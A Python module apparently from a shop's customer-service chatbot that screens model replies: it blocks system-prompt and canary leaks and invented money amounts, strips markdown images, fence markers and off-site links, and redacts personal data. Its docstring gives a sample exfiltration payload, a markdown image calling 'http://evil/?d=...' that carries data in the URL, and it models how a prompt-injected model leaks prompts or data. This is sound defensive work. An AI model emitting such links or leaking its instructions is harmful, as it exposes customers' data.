"""
output_guard.py: the LAST check, on the reply, before the customer sees it.

Even with every input guard, assume the model may have been tricked. What can a tricked
model do with only its REPLY?

    leak the system prompt         -> canary token or the rules header in the reply      BLOCK
    leak personal data             -> raw PII in the reply                               REDACT
    exfiltrate through a link      -> ![img](http://evil/?d=...) is fetched by the chat
                                      window automatically, carrying data in the URL     REMOVE
    repeat a fence marker          -> "<<<UNTRUSTED ..." in a reply is never useful      REMOVE
    invent money                   -> "you will get Rs 50,000" when no tool said 50000   BLOCK

BLOCK  : the whole reply is replaced by a safe fallback ("a colleague will reply").
REDACT / REMOVE : the reply is fixed and still sent; the reasons are logged.

Allowed link domains come from the caller (default: our own help site only).
"""
import re
from dataclasses import dataclass, field

from guards.pii import redact

URL = re.compile(r"(?i)\bhttps?://[^\s)\]>\"']+|\bwww\.[^\s)\]>\"']+")
MARKDOWN_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
MARKER = re.compile(r"<<<(?:UNTRUSTED|END)[^>]*>>>")
AMOUNT = re.compile(r"(?i)(?:rs\.?|inr|₹)\s?(\d[\d,]*)")


def amounts_in(text: str) -> set[int]:
    return {int(m.replace(",", "")) for m in AMOUNT.findall(text) if m.replace(",", "").isdigit()}


def _domain(url: str) -> str:
    url = re.sub(r"(?i)^https?://", "", url)
    return url.split("/")[0].split(":")[0].split("?")[0].lower().removeprefix("www.")


@dataclass(frozen=True)
class OutputVerdict:
    text: str                                   # what the customer will see
    blocked: bool
    reasons: tuple[str, ...] = ()


@dataclass
class OutputGuard:
    canary: str
    rules_header: str
    fallback: str
    allowed_domains: frozenset[str] = field(default_factory=lambda: frozenset({"help.shopeasy.example"}))

    def check(self, reply: str, evidence: list[str]) -> OutputVerdict:
        """
        reply    : the model's answer
        evidence : texts the answer may draw on (customer message, tool results). Amounts in the
                   reply must appear in one of them.
        """
        squashed = re.sub(r"\W", "", reply).lower()
        if self.canary and re.sub(r"\W", "", self.canary).lower() in squashed:
            return OutputVerdict(self.fallback, True, ("canary_leak",))
        if re.sub(r"\W", "", self.rules_header).lower() in squashed:
            return OutputVerdict(self.fallback, True, ("prompt_leak",))

        known = set().union(*(amounts_in(text) for text in evidence)) if evidence else set()
        invented = sorted(amounts_in(reply) - known)
        if invented:
            return OutputVerdict(self.fallback, True, ("unsupported_amount",))

        reasons: list[str] = []
        text = reply
        if MARKDOWN_IMAGE.search(text):
            text = MARKDOWN_IMAGE.sub("", text)
            reasons.append("image_removed")
        if MARKER.search(text):
            text = MARKER.sub("", text)
            reasons.append("marker_removed")

        def keep_or_drop(match: re.Match[str]) -> str:
            if _domain(match.group(0)) in self.allowed_domains:
                return match.group(0)
            reasons.append("link_removed")
            return "[link removed]"
        text = URL.sub(keep_or_drop, text)

        cleaned = redact(text)
        if cleaned.found:
            reasons.append("pii_redacted")
        text = " ".join(cleaned.text.split()) if cleaned.text.strip() else self.fallback
        return OutputVerdict(text, False, tuple(dict.fromkeys(reasons)))
